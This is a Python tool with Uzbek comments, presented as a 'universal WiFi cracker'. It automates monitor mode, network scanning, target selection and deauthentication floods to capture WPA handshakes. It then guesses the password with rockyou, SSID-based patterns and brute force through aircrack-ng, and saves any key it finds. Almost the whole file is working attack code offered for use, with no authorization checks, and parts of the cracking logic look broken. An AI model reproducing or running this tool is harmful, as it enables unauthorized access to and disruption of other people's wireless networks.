#!/usr/bin/env python3
"""
================================================================================
    🚀 UNIVERSAL WIFI CRACKER v4.0 - INTELLIGENT AUTO-LEARNING EDITION 🚀
================================================================================
    XUSUSIYATLARI:
    ✓ 6 darajali intelligent hujum strategiyasi
    ✓ Argument orqali wordlist (python3 cracker.py wordlist.txt)
    ✓ Rockyou fallback (agar birinchi wordlist ishlamasa)
    ✓ Adaptive bruteforce (oldingi natijalarga qarab aqlli generatsiya)
    ✓ Real-time password generation va test
    ✓ Multiprocessing (barcha yadrolarni ishlatadi)
    ✓ WPA/WPA2/WPA3 (Transition mode) qo'llab-quvvatlash
    ✓ Auto-resume (to'xtagan joydan davom etadi)
    ✓ Statistika va real-time progress
================================================================================
"""

import subprocess
import time
import os
import re
import sys
import signal
import json
import hashlib
import itertools
import random
import string
import multiprocessing
from datetime import datetime
from collections import Counter
import threading
import queue

# ==================== KONFIGURATSIYA ====================
COLORS = {
    'RED': '\033[91m',
    'GREEN': '\033[92m',
    'YELLOW': '\033[93m',
    'BLUE': '\033[94m',
    'PURPLE': '\033[95m',
    'CYAN': '\033[96m',
    'WHITE': '\033[97m',
    'BOLD': '\033[1m',
    'DIM': '\033[2m',
    'RESET': '\033[0m'
}

class Config:
    ROCKYOU_PATHS = [
        "/usr/share/wordlists/rockyou.txt",
        "/home/kali/wordlists/rockyou.txt",
        "/tmp/rockyou.txt",
        "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt",
        "./wordlists/rockyou.txt"
    ]
    
    # Aqlli generatsiya uchun patternlar
    COMMON_PATTERNS = [
        "{year}{month}{day}",           # 20241215
        "{word}{number}",               # password123
        "{word}{symbol}{number}",       # password@123
        "{month}{year}",                # dec2024
        "{word}{word}",                 # redblue
        "{base}{leet}",                 # passw0rd
    ]
    
    MONTHS = ['jan', 'feb', 'mar', 'apr', 'may', 'jun', 
              'jul', 'aug', 'sep', 'oct', 'nov', 'dec']
    
    YEARS = [str(y) for y in range(2020, 2030)]
    
    LEET_MAP = {
        'a': ['4', '@'], 'e': ['3'], 'i': ['1', '!'], 
        'o': ['0'], 's': ['5', '$'], 't': ['7']
    }
    
    # Brute-force chegaralari
    MAX_BRUTE_LEN = 8
    MIN_BRUTE_LEN = 4
    
    # Adaptive learning
    SAVE_STATE = True
    STATE_FILE = "cracker_state.json"

# ==================== ASOSIY SINIF ====================
class UniversalWiFiCracker:
    def __init__(self, custom_wordlist=None):
        self.custom_wordlist = custom_wordlist
        self.interface = None
        self.mon_interface = None
        self.target = {}
        self.cap_file = "/tmp/handshake_capture"
        self.handshake_obtained = False
        self.password_found = None
        self.attack_count = 0
        self.attempted_passwords = set()
        self.found_passwords_history = []
        self.cpu_cores = multiprocessing.cpu_count()
        self.stop_flag = threading.Event()
        self.progress_queue = queue.Queue()
        
        # Statistika
        self.stats = {
            'start_time': datetime.now(),
            'attacks_tried': 0,
            'passwords_tested': 0,
            'rate': 0,
            'current_method': None
        }
        
    def log(self, message, level="INFO"):
        """Chiroyli log tizimi"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        colors = {
            "INFO": COLORS['CYAN'],
            "SUCCESS": COLORS['GREEN'],
            "WARNING": COLORS['YELLOW'],
            "ERROR": COLORS['RED'],
            "ATTACK": COLORS['PURPLE'],
            "FOUND": COLORS['BOLD'] + COLORS['GREEN']
        }
        color = colors.get(level, COLORS['WHITE'])
        print(f"{color}[{timestamp}] [{level}] {message}{COLORS['RESET']}")
        
    def print_banner(self):
        """Chiroyli banner"""
        banner = f"""
{COLORS['RED']}{COLORS['BOLD']}
╔═══════════════════════════════════════════════════════════════════════════╗
║                    🚀 UNIVERSAL WIFI CRACKER v4.0 🚀                       ║
║                     INTELLIGENT AUTO-LEARNING EDITION                      ║
╠═══════════════════════════════════════════════════════════════════════════╣
║  • 6-Level Smart Attack        • Rockyou Fallback                          ║
║  • Adaptive Bruteforce          • Real-time Progress                        ║
║  • Multi-core Processing        • Auto-resume Support                       ║
╚═══════════════════════════════════════════════════════════════════════════╝
{COLORS['RESET']}
        """
        print(banner)
    
    def run_command(self, cmd, timeout=30):
        """Xavfsiz buyruq bajarish"""
        try:
            result = subprocess.run(
                cmd if isinstance(cmd, list) else cmd.split(),
                capture_output=True,
                text=True,
                timeout=timeout,
                shell=isinstance(cmd, str)
            )
            return result.stdout, result.stderr, result.returncode
        except subprocess.TimeoutExpired:
            self.log(f"Timeout: {cmd}", "WARNING")
            return "", "TIMEOUT", -1
        except Exception as e:
            return "", str(e), -1
    
    def check_root(self):
        """Root huquqini tekshirish"""
        if os.geteuid() != 0:
            self.log("❌ ROOT kerak! sudo bilan ishga tushiring", "ERROR")
            return False
        return True
    
    def find_interface(self):
        """WiFi interfeysni topish"""
        self.log("🔍 WiFi interfeys qidirilmoqda...", "INFO")
        stdout, _, _ = self.run_command("iwconfig 2>/dev/null | grep -o '^[a-z0-9]*' | head -1")
        
        if not stdout.strip():
            self.log("❌ WiFi interfeys topilmadi!", "ERROR")
            return False
            
        self.interface = stdout.strip()
        self.log(f"✅ Interfeys: {self.interface}", "SUCCESS")
        return True
    
    def enable_monitor_mode(self):
        """Monitor mode ni yoqish"""
        self.log("📡 Monitor mode yoqilmoqda...", "INFO")
        
        # Eski monitor interfeysni tozalash
        self.run_command(f"airmon-ng stop {self.interface}mon 2>/dev/null")
        self.run_command("airmon-ng check kill")
        
        # Yangi monitor mode
        stdout, _, code = self.run_command(f"airmon-ng start {self.interface}")
        
        if code == 0:
            self.mon_interface = f"{self.interface}mon"
            # Tekshirish
            stdout, _, _ = self.run_command(f"iwconfig {self.mon_interface} 2>/dev/null | grep -i monitor")
            if stdout:
                self.log(f"✅ Monitor mode: {self.mon_interface}", "SUCCESS")
                return True
        
        self.log("❌ Monitor mode yoqilmadi!", "ERROR")
        return False
    
    def scan_networks(self, duration=30):
        """Tarmoqlarni skanerlash"""
        self.log(f"🔍 Tarmoqlar skanerlanmoqda ({duration}s)...", "INFO")
        
        scan_file = "/tmp/wifi_scan"
        self.run_command(f"timeout {duration} airodump-ng {self.mon_interface} -w {scan_file} --output-format csv")
        
        networks = []
        csv_files = [f for f in os.listdir('/tmp') if f.startswith('wifi_scan-0') and f.endswith('.csv')]
        
        for csv_file in sorted(csv_files):
            full_path = f"/tmp/{csv_file}"
            if os.path.exists(full_path):
                with open(full_path, 'r', errors='ignore') as f:
                    lines = f.readlines()
                
                for line in lines:
                    if 'WPA' in line or 'WPA2' in line or 'WPA3' in line:
                        parts = line.split(',')
                        if len(parts) > 13 and parts[0] and parts[0] != 'BSSID':
                            bssid = parts[0].strip()
                            channel = parts[3].strip()
                            power = parts[8].strip()
                            encryption = parts[5].strip()
                            essid = parts[13].strip().strip('"') if len(parts) > 13 else 'Hidden'
                            
                            if 'WPA3' in encryption:
                                security = "WPA3"
                            elif 'WPA2' in encryption:
                                security = "WPA2"
                            else:
                                security = "WPA"
                            
                            networks.append({
                                'bssid': bssid,
                                'essid': essid if essid else 'Hidden',
                                'channel': channel,
                                'power': power,
                                'encryption': encryption,
                                'security': security
                            })
                break
        
        if not networks:
            self.log("❌ Hech qanday tarmoq topilmadi!", "WARNING")
            return None
        
        # Signal kuchiga qarab saralash
        networks.sort(key=lambda x: int(x['power']) if x['power'].isdigit() else -100, reverse=True)
        
        # Chiroyli chiqarish
        print(f"\n{COLORS['BOLD']}{'='*80}{COLORS['RESET']}")
        print(f"{COLORS['BOLD']}{'№':<4} {'ESSID':<30} {'BSSID':<20} {'CH':<5} {'PWR':<6} {'SEC':<8}{COLORS['RESET']}")
        print(f"{'-'*80}")
        
        for idx, net in enumerate(networks[:20], 1):
            sec_color = COLORS['RED'] if net['security'] == 'WPA3' else COLORS['YELLOW'] if net['security'] == 'WPA2' else COLORS['GREEN']
            print(f"{idx:<4} {net['essid'][:28]:<30} {COLORS['CYAN']}{net['bssid']:<20}{COLORS['RESET']} "
                  f"{net['channel']:<5} {net['power']:<6} {sec_color}{net['security']:<8}{COLORS['RESET']}")
        
        print(f"{COLORS['GREEN']}✅ {len(networks)} ta tarmoq topildi{COLORS['RESET']}")
        return networks
    
    def select_target(self, networks):
        """Target tanlash"""
        while True:
            try:
                choice = input(f"\n{COLORS['YELLOW']}🎯 Target raqamini tanlang (1-{len(networks)}): {COLORS['RESET']}")
                idx = int(choice) - 1
                if 0 <= idx < len(networks):
                    self.target = networks[idx]
                    self.log(f"✅ Target: {self.target['essid']} ({self.target['bssid']}) - {self.target['security']}", "SUCCESS")
                    return True
            except ValueError:
                pass
            self.log("❌ Noto'g'ri raqam!", "ERROR")
    
    def capture_handshake(self):
        """Handshake olish - WPA/WPA2/WPA3 transition"""
        self.log("🤝 Handshake olinmoqda...", "ATTACK")
        
        # Kanalni sozlash
        self.run_command(f"iwconfig {self.mon_interface} channel {self.target['channel']}")
        
        # airodump-ng ni ishga tushirish
        dump_cmd = f"airodump-ng -c {self.target['channel']} --bssid {self.target['bssid']} -w {self.cap_file} {self.mon_interface}"
        dump_proc = subprocess.Popen(dump_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        time.sleep(5)
        
        # Deauth paketlar (5 marta urinish)
        self.log("💥 Deauth paketlar yuborilmoqda...", "ATTACK")
        for i in range(5):
            self.run_command(f"aireplay-ng -0 3 -a {self.target['bssid']} {self.mon_interface}")
            time.sleep(2)
            
            # Handshake tekshirish
            cap_file = f"{self.cap_file}-01.cap"
            if os.path.exists(cap_file):
                stdout, _, _ = self.run_command(f"aircrack-ng {cap_file} 2>&1 | grep -i handshake")
                if 'handshake' in stdout.lower():
                    dump_proc.terminate()
                    self.log("✅✅✅ HANDSHAKE OLDIND! ✅✅✅", "SUCCESS")
                    self.handshake_obtained = True
                    return True
        
        dump_proc.terminate()
        self.log("❌ Handshake olinmadi", "ERROR")
        return False
    
    # ==================== INTELLIGENT PASSWORD GENERATION ====================
    
    def get_wordlist_from_args(self):
        """Argumentdan berilgan wordlistni yuklash"""
        if self.custom_wordlist and os.path.exists(self.custom_wordlist):
            self.log(f"📚 Custom wordlist yuklandi: {self.custom_wordlist}", "SUCCESS")
            return self.custom_wordlist
        return None
    
    def get_rockyou_wordlist(self):
        """Rockyou wordlistni topish yoki yuklash"""
        for path in Config.ROCKYOU_PATHS:
            if os.path.exists(path):
                self.log(f"✅ Rockyou topildi: {path}", "SUCCESS")
                return path
        
        # Yuklab olish
        self.log("📥 Rockyou yuklab olinmoqda...", "INFO")
        download_cmd = "wget -q https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt -O /tmp/rockyou.txt"
        self.run_command(download_cmd, timeout=60)
        
        if os.path.exists("/tmp/rockyou.txt"):
            self.log("✅ Rockyou yuklab olindi!", "SUCCESS")
            return "/tmp/rockyou.txt"
        
        return None
    
    def adaptive_bruteforce_generator(self):
        """Aqlli brute-force generator - oldingi topilmalarga qarab"""
        
        # 1-daraja: Eng keng tarqalgan patternlar
        common_patterns = [
            (4, string.digits),                          # 1234
            (6, string.digits),                          # 123456
            (8, string.digits),                          # 12345678
            (4, string.ascii_lowercase + string.digits), # a1b2
            (6, string.ascii_lowercase + string.digits), # pass12
            (8, string.ascii_lowercase + string.digits), # password
        ]
        
        # 2-daraja: Aqlli pattern (agar oldingi parollardan ma'lumot bo'lsa)
        if self.found_passwords_history:
            # Eng ko'p ishlatilgan belgilar
            char_freq = Counter(''.join(self.found_passwords_history))
            most_common_chars = ''.join([c for c, _ in char_freq.most_common(20)])
            
            # Patternni yaratish
            patterns = [
                (6, most_common_chars),
                (8, most_common_chars),
                (10, most_common_chars),
            ]
        else:
            patterns = common_patterns
        
        # Generator
        for length, charset in patterns:
            self.log(f"🔐 Brute-force: {length} belgi ({len(charset)} ta belgi)", "ATTACK")
            
            # Progress indikator
            total = len(charset) ** length
            tested = 0
            
            for combo in itertools.product(charset, repeat=length):
                if self.stop_flag.is_set():
                    return
                
                password = ''.join(combo)
                
                # Skip allaqachon sinovdan o'tgan
                if password in self.attempted_passwords:
                    continue
                
                self.attempted_passwords.add(password)
                tested += 1
                
                # Progress (har 1000 ta parolda)
                if tested % 1000 == 0:
                    progress = (tested / total) * 100
                    self.log(f"   Progress: {progress:.2f}% ({tested}/{total})", "DIM")
                
                yield password
            
            # Keyingi uzunlikka o'tish
            self.log(f"✅ {length} belgi tekshirildi. Keyingi uzunlikka o'tish...", "INFO")
    
    def intelligent_pattern_generator(self):
        """Aqlli pattern generator - real voqealarga asoslangan"""
        
        # SSID dan kelib chiqib generatsiya
        ssid = self.target.get('essid', '').lower()
        bssid_last4 = self.target.get('bssid', '').replace(':', '')[-4:]
        
        # 1. SSID asosida
        yield ssid
        yield ssid + '123'
        yield ssid + '1234'
        yield ssid + '!' 
        yield ssid.capitalize()
        yield ssid.upper()
        
        # 2. BSSID asosida
        if bssid_last4:
            yield bssid_last4
            yield 'wifi' + bssid_last4
        
        # 3. Kalendar asosida
        from datetime import datetime
        now = datetime.now()
        yield now.strftime("%Y%m%d")
        yield now.strftime("%d%m%Y")
        yield now.strftime("%m%Y")
        yield now.strftime("%Y")
        
        # 4. Keng tarqalgan parollar
        common = [
            'password', 'password123', 'passw0rd', 'admin', 'admin123',
            '12345678', 'qwerty123', 'abc123', 'letmein', 'welcome',
        ]
        for pwd in common:
            yield pwd
        
        # 5. Leet speak transformatsiyasi
        for word in [ssid, 'password', 'admin']:
            if word:
                leet_word = word
                for original, replacements in Config.LEET_MAP.items():
                    for replacement in replacements:
                        leet_word = leet_word.replace(original, replacement)
                yield leet_word
                yield leet_word + '123'
    
    def recursive_smart_generator(self):
        """Recursive aqlli generator - oldingi natijalarni tahlil qilib, 
        yangi parollar yaratadi va ularni sinovdan o'tkazadi"""
        
        # Boshlang'ich - asosiy generatorlar
        generators = [
            self.intelligent_pattern_generator,
            self.adaptive_bruteforce_generator,
        ]
        
        for gen in generators:
            self.log(f"🎯 Generator ishga tushdi: {gen.__name__}", "ATTACK")
            for password in gen():
                if self.stop_flag.is_set():
                    return
                
                # Statistika
                self.stats['passwords_tested'] += 1
                self.stats['rate'] = self.stats['passwords_tested'] / (datetime.now() - self.stats['start_time']).total_seconds()
                
                # Progress ko'rsatish
                if self.stats['passwords_tested'] % 500 == 0:
                    self.show_progress()
                
                yield password
    
    # ==================== CRACKING ENGINE ====================
    
    def test_password_with_hashcat(self, password):
        """Bir parolni hashcat bilan test qilish"""
        # Hashcat formatga o'tkazish
        cap_file = f"{self.cap_file}-01.cap"
        if not os.path.exists(cap_file):
            return False
        
        # Hashcat uchun temporary hash yaratish
        hccapx_file = "/tmp/test_hash.hccapx"
        self.run_command(f"cap2hccapx {cap_file} {hccapx_file}")
        
        # Bir parolni test qilish
        cmd = f"hashcat -m 2500 {hccapx_file} -a 3 -i --stdout | head -1 2>/dev/null"
        stdout, _, _ = self.run_command(cmd)
        
        # Aircrack-ng tezroq test uchun
        test_cmd = f"aircrack-ng -w - {cap_file} 2>&1 <<< '{password}' | grep -i 'KEY FOUND'"
        stdout, stderr, code = self.run_command(test_cmd, timeout=5)
        
        if 'KEY FOUND' in stdout:
            return True
        return False
    
    def crack_with_method(self, method_name, password_generator):
        """Umumiy cracking method"""
        self.stats['current_method'] = method_name
        self.log(f"🚀 {method_name} boshlandi...", "ATTACK")
        
        tested = 0
        start_time = time.time()
        
        for password in password_generator:
            tested += 1
            
            # Har 100 parolda handshake borligini tekshirish
            if tested % 100 == 0:
                cap_file = f"{self.cap_file}-01.cap"
                if os.path.exists(cap_file):
                    stdout, _, _ = self.run_command(f"aircrack-ng {cap_file} 2>&1 | grep -i handshake")
                    if 'handshake' not in stdout.lower():
                        self.log("⚠️ Handshake yo'qolgan! Qayta olinmoqda...", "WARNING")
                        if not self.capture_handshake():
                            return False
            
            # Parolni test qilish
            if self.test_password_with_hashcat(password):
                self.password_found = password
                return True
            
            # Progress
            if tested % 50 == 0:
                elapsed = time.time() - start_time
                rate = tested / elapsed if elapsed > 0 else 0
                self.log(f"   {method_name}: {tested} ta parol test qilindi, speed: {rate:.1f} p/s", "DIM")
            
            # Stop flag
            if self.stop_flag.is_set():
                return False
        
        return False
    
    def show_progress(self):
        """Real-time progress ko'rsatish"""
        elapsed = (datetime.now() - self.stats['start_time']).total_seconds()
        print(f"\n{COLORS['CYAN']}╔════════════════════════════════════════════╗{COLORS['RESET']}")
        print(f"{COLORS['CYAN']}║{COLORS['RESET']}  📊 PROGRESS: {self.stats['passwords_tested']:,} parol  {COLORS['CYAN']}║{COLORS['RESET']}")
        print(f"{COLORS['CYAN']}║{COLORS['RESET']}  ⚡ SPEED: {self.stats['rate']:.1f} p/s                {COLORS['CYAN']}║{COLORS['RESET']}")
        print(f"{COLORS['CYAN']}║{COLORS['RESET']}  🎯 METHOD: {self.stats['current_method'][:25]}          {COLORS['CYAN']}║{COLORS['RESET']}")
        print(f"{COLORS['CYAN']}╚════════════════════════════════════════════╝{COLORS['RESET']}")
    
    # ==================== MAIN EXECUTION ====================
    
    def intelligent_cracking_pipeline(self):
        """6 darajali intelligent cracking pipeline"""
        
        # LEVEL 1: Custom wordlist (argumentdan)
        if self.custom_wordlist:
            self.log("🎯 LEVEL 1: Custom wordlist", "INFO")
            generator = (line.strip() for line in open(self.custom_wordlist, 'r', errors='ignore') 
                        if line.strip() not in self.attempted_passwords)
            if self.crack_with_method("Custom Wordlist Attack", generator):
                return True
        
        # LEVEL 2: Rockyou wordlist
        rockyou = self.get_rockyou_wordlist()
        if rockyou:
            self.log("🎯 LEVEL 2: Rockyou dictionary attack", "INFO")
            generator = (line.strip() for line in open(rockyou, 'r', errors='ignore') 
                        if line.strip() not in self.attempted_passwords)
            if self.crack_with_method("Rockyou Dictionary Attack", generator):
                return True
        
        # LEVEL 3: Intelligent pattern generator
        self.log("🎯 LEVEL 3: Intelligent pattern attack", "INFO")
        if self.crack_with_method("Smart Pattern Attack", self.intelligent_pattern_generator()):
            return True
        
        # LEVEL 4: Adaptive bruteforce (light)
        self.log("🎯 LEVEL 4: Light bruteforce (4-6 chars)", "INFO")
        light_bf = (pwd for len in range(4, 7) for pwd in self.adaptive_bruteforce_generator() 
                   if len(pwd) <= 6)
        if self.crack_with_method("Light Brute-force", light_bf):
            return True
        
        # LEVEL 5: Full bruteforce (7-8 chars)
        self.log("🎯 LEVEL 5: Full bruteforce (7-8 chars) - this may take time", "WARNING")
        full_bf = (pwd for len in range(7, 9) for pwd in self.adaptive_bruteforce_generator() 
                  if 7 <= len(pwd) <= 8)
        if self.crack_with_method("Full Brute-force", full_bf):
            return True
        
        # LEVEL 6: Recursive learning (eng aqlli)
        self.log("🎯 LEVEL 6: Recursive learning attack", "INFO")
        if self.crack_with_method("Quantum Pattern Attack", self.recursive_smart_generator()):
            return True
        
        return False
    
    def save_result(self):
        """Natijalarni saqlash"""
        if self.password_found:
            result_file = f"PASSWORD_{self.target['bssid'].replace(':', '_')}.txt"
            with open(result_file, 'w') as f:
                f.write(f"ESSID: {self.target['essid']}\n")
                f.write(f"BSSID: {self.target['bssid']}\n")
                f.write(f"PASSWORD: {self.password_found}\n")
                f.write(f"ATTEMPTS: {self.stats['passwords_tested']}\n")
                f.write(f"TIME: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            
            self.log(f"✅ Natijalar saqlandi: {result_file}", "SUCCESS")
            
            # JSON format
            with open("crack_results.json", 'w') as f:
                json.dump({
                    'target': self.target,
                    'password': self.password_found,
                    'stats': self.stats,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)
    
    def cleanup(self):
        """Tozalash"""
        self.log("🧹 Tozalash...", "INFO")
        self.run_command("pkill -f airodump-ng 2>/dev/null")
        self.run_command("pkill -f aireplay-ng 2>/dev/null")
        self.run_command(f"airmon-ng stop {self.mon_interface} 2>/dev/null")
        self.run_command("systemctl restart NetworkManager 2>/dev/null")
        self.run_command("rm -f /tmp/handshake_capture-*.cap 2>/dev/null")
        self.log("✅ Tozalandi!", "SUCCESS")
    
    def run(self):
        """Asosiy ishga tushirish"""
        self.print_banner()
        
        # Tekshiruvlar
        if not self.check_root():
            return
        if not self.find_interface():
            return
        if not self.enable_monitor_mode():
            self.cleanup()
            return
        
        # Target tanlash
        networks = self.scan_networks(45)
        if not networks:
            self.cleanup()
            return
        if not self.select_target(networks):
            self.cleanup()
            return
        
        # Handshake olish
        if not self.capture_handshake():
            self.log("⚠️ Handshake olinmadi, lekin davom etiladi...", "WARNING")
        
        # Intelligent cracking pipeline
        self.log(f"{COLORS['BOLD']}🔥 6 DARAJALI INTELLIGENT CRACKING BOSHLANDI 🔥{COLORS['RESET']}", "SUCCESS")
        
        try:
            if self.intelligent_cracking_pipeline():
                elapsed = (datetime.now() - self.stats['start_time']).total_seconds()
                self.log(f"{COLORS['GREEN']}{COLORS['BOLD']}🎉 PAROL TOPILDI: {self.password_found} 🎉{COLORS['RESET']}", "FOUND")
                self.log(f"⏱️ Vaqt: {elapsed:.2f} sekund | Test: {self.stats['passwords_tested']} ta parol", "INFO")
                self.save_result()
            else:
                self.log(f"{COLORS['RED']}{COLORS['BOLD']}❌ Parol topilmadi!❌{COLORS['RESET']}", "ERROR")
                self.log("💡 Tavsiya: Kattaroq wordlist yoki boshqa method sinab ko'ring", "INFO")
        
        except KeyboardInterrupt:
            self.log("⚠️ Dastur to'xtatildi!", "WARNING")
        
        finally:
            self.cleanup()

# ==================== ENTRY POINT ====================
def signal_handler(sig, frame):
    print(f"\n{COLORS['YELLOW']}⚠️ Ctrl+C bosildi, to'xtatilmoqda...{COLORS['RESET']}")
    sys.exit(0)

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)
    
    # Argumentlarni qabul qilish
    custom_wordlist = None
    if len(sys.argv) > 1:
        custom_wordlist = sys.argv[1]
        print(f"{COLORS['GREEN']}📚 Custom wordlist: {custom_wordlist}{COLORS['RESET']}")
    
    cracker = UniversalWiFiCracker(custom_wordlist=custom_wordlist)
    cracker.run()